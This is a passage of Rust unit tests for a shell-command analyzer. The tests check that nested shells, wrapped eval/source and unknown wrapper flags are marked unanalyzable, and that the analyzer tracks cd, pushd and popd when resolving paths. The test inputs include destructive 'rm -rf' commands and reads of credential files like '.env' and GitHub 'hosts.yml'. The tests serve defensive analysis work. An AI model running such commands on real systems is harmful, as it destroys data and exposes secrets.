            "{wrapped_env_s:?}"
        );

        let ps_unicode = parse("pwsh –NoProfile —Command 'git log -1'", Shell::PowerShell, Budget::default());
        assert!(ps_unicode.analyzable, "{ps_unicode:?}");
        assert_eq!(argvs(&ps_unicode), vec![vec!["git", "log", "-1"]]);

        let ps_nested = parse("pwsh –c 'pwsh —Command \"git status\"'", Shell::PowerShell, Budget::default());
        assert!(!ps_nested.analyzable, "nested pwsh must not stay analyzable: {ps_nested:?}");
        assert_eq!(ps_nested.reason.as_deref(), Some("nested shell"));

        let unknown_opt = bash("stdbuf --unknown-future-opt 0 rm -rf victim");
        assert!(!unknown_opt.analyzable, "unknown wrapper flag must not be analyzable: {unknown_opt:?}");
        for cmd in ["builtin eval 'rm -rf victim'", "command eval 'echo hi'", "builtin source /tmp/x"] {
            let p = bash(cmd);
            assert!(
                !p.analyzable && p.reason.as_deref().is_some_and(|r| r.contains("runs arbitrary code")),
                "wrapped eval/source must not be analyzable: {cmd}: {p:?}"
            );
        }
    }

    #[test]
    fn literal_candidates_tracks_cd_pushd_popd_subshells_pipelines_and_unknown_cwd() {
        let cwd_of = |src: &str, path: &str| -> Vec<Option<String>> {
            literal_candidates_with_cwd(src, Shell::Bash, Budget::default(), Some("/work"), Some("/home/test"))
                .into_iter()
                .filter(|e| e.path == path)
                .map(|e| e.cwd.map(|s| s.replace('\\', "/")))
                .collect()
        };

        assert_eq!(cwd_of("cd ~ && cat .config/gh/hosts.yml", ".config/gh/hosts.yml"), vec![Some("/home/test".into())]);
        assert_eq!(
            cwd_of("cd ~ && cd /tmp && cat .config/gh/hosts.yml", ".config/gh/hosts.yml"),
            vec![Some("/tmp".into())]
        );
        assert_eq!(
            cwd_of("(cd ~ && cat notes.txt) && cat .config/gh/hosts.yml", "notes.txt"),
            vec![Some("/home/test".into())]
        );
        assert_eq!(
            cwd_of("(cd ~ && cat notes.txt) && cat .config/gh/hosts.yml", ".config/gh/hosts.yml"),
            vec![Some("/work".into())]
        );
        assert_eq!(cwd_of("cd ~ | cat .config/gh/hosts.yml", ".config/gh/hosts.yml"), vec![Some("/work".into())]);
        assert_eq!(cwd_of("pushd ~ && cat .env && popd && cat notes.txt", ".env"), vec![Some("/home/test".into())]);
        assert_eq!(cwd_of("pushd ~ && cat .env && popd && cat notes.txt", "notes.txt"), vec![Some("/work".into())]);
        assert_eq!(cwd_of("cd /tmp && cd - && cat .env", ".env"), vec![Some("/work".into())]);
        assert_eq!(cwd_of("cd $UNKNOWN && cat .env", ".env"), vec![None]);
        assert_eq!(
            literal_candidates_with_cwd("cd && cat .env", Shell::Bash, Budget::default(), Some("/work"), None)
                .into_iter()
                .find(|e| e.path == ".env")
                .and_then(|e| e.cwd),
            None
        );
        assert_eq!(cwd_of("cd ~/sub && cat .env", ".env"), vec![Some("/home/test/sub".into())]);
        assert_eq!(cwd_of("cd ~+/sub && cat .env", ".env"), vec![Some("/work/sub".into())]);
        assert_eq!(cwd_of(r#"cd "~" && cat .env"#, ".env"), vec![Some("/work/~".into())]);
        assert_eq!(cwd_of("builtin cd ~ && cat .env", ".env"), vec![Some("/home/test".into())]);
        assert_eq!(
            cwd_of("cd /tmp && cat .env && cd ~ && cat .env", ".env"),
            vec![Some("/tmp".into()), Some("/home/test".into())]
        );

        let ps = literal_candidates_with_cwd(
            "cd ~; Get-Content .env",
            Shell::PowerShell,
            Budget::default(),
            Some("/work"),
            Some("/home/test"),
        );
        assert!(
            ps.iter()
                .any(|e| e.path == ".env"
                    && e.cwd.as_deref().map(|s| s.replace('\\', "/")).as_deref() == Some("/home/test")),
            "{ps:?}"
        );
    }
}
